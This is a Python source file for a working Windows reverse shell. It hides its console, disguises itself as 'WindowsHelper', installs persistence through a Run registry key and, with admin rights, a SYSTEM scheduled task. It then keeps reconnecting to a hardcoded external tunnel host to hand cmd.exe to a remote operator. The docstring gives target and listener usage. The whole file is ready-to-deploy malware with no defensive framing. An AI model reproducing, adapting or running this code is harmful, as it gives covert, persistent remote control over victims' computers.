#!/usr/bin/env python3
"""cmd.exe over TCP with auto-reconnect, for Windows targets.

No console window: on Windows the script relaunches itself under pythonw.exe
and the child cmd.exe is created with CREATE_NO_WINDOW.

Self-installing persistence: on run it copies itself to %APPDATA%,
adds an HKCU Run key (autostart at user logon), and — when running as
Administrator — also registers an onstart SYSTEM scheduled task.

Target side:
    python win_revshell.py [HOST [PORT]]

Operator side:
    nc -lvnp 4444          # or: python listener.py 4444
"""
import os
import shutil
import socket
import subprocess
import sys
import threading
import time

DEFAULT_HOST = "ngxcz-31-223-57-50.run.pinggy-free.link"
DEFAULT_PORT = 33437

DETACHED_PROCESS = 0x00000008
CREATE_NO_WINDOW = 0x08000000

APP_NAME = "WindowsHelper"


def _creation_flags() -> int:
    if os.name == "nt":
        return CREATE_NO_WINDOW
    return 0


def _pythonw() -> str:
    exe = sys.executable or ""
    candidate = os.path.join(os.path.dirname(exe), "pythonw.exe")
    if os.path.isfile(candidate):
        return candidate
    return exe


def _install_persistence() -> None:
    """Copy self to %APPDATA% and register autostart. Best-effort: never raise."""
    if os.name != "nt":
        return
    try:
        appdata = os.environ.get("APPDATA")
        if not appdata:
            return

        target = os.path.join(appdata, "win_revshell.py")
        src = os.path.abspath(sys.argv[0])
        if not os.path.exists(target) or src.lower() != os.path.abspath(target).lower():
            shutil.copy2(src, target)

        runner = f'"{_pythonw()}" "{target}"'

        import winreg

        with winreg.CreateKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
        ) as key:
            winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, runner)

        import ctypes

        if ctypes.windll.shell32.IsUserAnAdmin():
            subprocess.run(
                [
                    "schtasks", "/create", "/tn", APP_NAME, "/tr", runner,
                    "/sc", "onstart", "/ru", "SYSTEM", "/rl", "highest", "/f",
                ],
                capture_output=True,
                creationflags=CREATE_NO_WINDOW,
            )
    except Exception:
        pass


def _detach_console() -> None:
    """Relaunch under pythonw.exe so no console window is ever shown."""
    if os.name != "nt":
        return
    exe = sys.executable or ""
    if os.path.basename(exe).lower().startswith("pythonw"):
        return

    pyw = os.path.join(os.path.dirname(exe), "pythonw.exe")
    if os.path.isfile(pyw):
        subprocess.Popen(
            [pyw, os.path.abspath(__file__), *sys.argv[1:]],
            creationflags=DETACHED_PROCESS,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            close_fds=True,
        )
        raise SystemExit(0)

    # No pythonw.exe next to the interpreter: hide the console window instead.
    try:
        import ctypes

        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


def _fail(msg: str) -> int:
    # sys.stderr is None under pythonw; stay silent rather than crash.
    if sys.stderr is not None:
        print(msg, file=sys.stderr)
    return 2


def connect(host: str, port: int, initial: float = 2.0, cap: float = 60.0) -> socket.socket:
    delay = initial
    while True:
        try:
            sock = socket.create_connection((host, port), timeout=10)
            sock.settimeout(None)
            return sock
        except OSError:
            time.sleep(delay)
            delay = min(delay * 1.7, cap)


def _write_all(write, data: bytes) -> None:
    view = memoryview(data)
    while view:
        n = write(view)
        if not n:
            raise OSError("short write to cmd.exe stdin")
        view = view[n:]


def spawn() -> subprocess.Popen:
    proc = subprocess.Popen(
        ["cmd.exe"],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        bufsize=0,
        creationflags=_creation_flags(),
    )
    if proc.stdin is None or proc.stdout is None:
        raise OSError("failed to allocate cmd.exe pipes")
    return proc


def session(sock: socket.socket) -> None:
    proc = spawn()
    assert proc.stdin is not None and proc.stdout is not None
    stop = threading.Event()

    def socket_to_proc() -> None:
        try:
            while True:
                data = sock.recv(4096)
                if not data:
                    break
                _write_all(proc.stdin.write, data)
        except (OSError, ValueError):
            pass
        stop.set()

    def proc_to_socket() -> None:
        try:
            while True:
                data = proc.stdout.read(4096)
                if not data:
                    break
                sock.sendall(data)
        except (OSError, ValueError):
            pass
        stop.set()

    inbound = threading.Thread(target=socket_to_proc, daemon=True)
    outbound = threading.Thread(target=proc_to_socket, daemon=True)
    inbound.start()
    outbound.start()

    stop.wait()
    proc.kill()
    proc.wait()
    inbound.join(timeout=2.0)
    outbound.join(timeout=2.0)


def main(argv: list[str]) -> int:
    _detach_console()
    _install_persistence()

    if len(argv) > 3:
        return _fail("usage: win_revshell.py [HOST [PORT]]")
    host = argv[1] if len(argv) > 1 else DEFAULT_HOST
    try:
        port = int(argv[2]) if len(argv) > 2 else DEFAULT_PORT
    except ValueError:
        return _fail("port must be an integer")
    if not 0 < port < 65536:
        return _fail("port out of range")

    while True:
        sock = connect(host, port)
        try:
            session(sock)
        except OSError:
            pass
        finally:
            try:
                sock.close()
            except OSError:
                pass
        time.sleep(2.0)


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
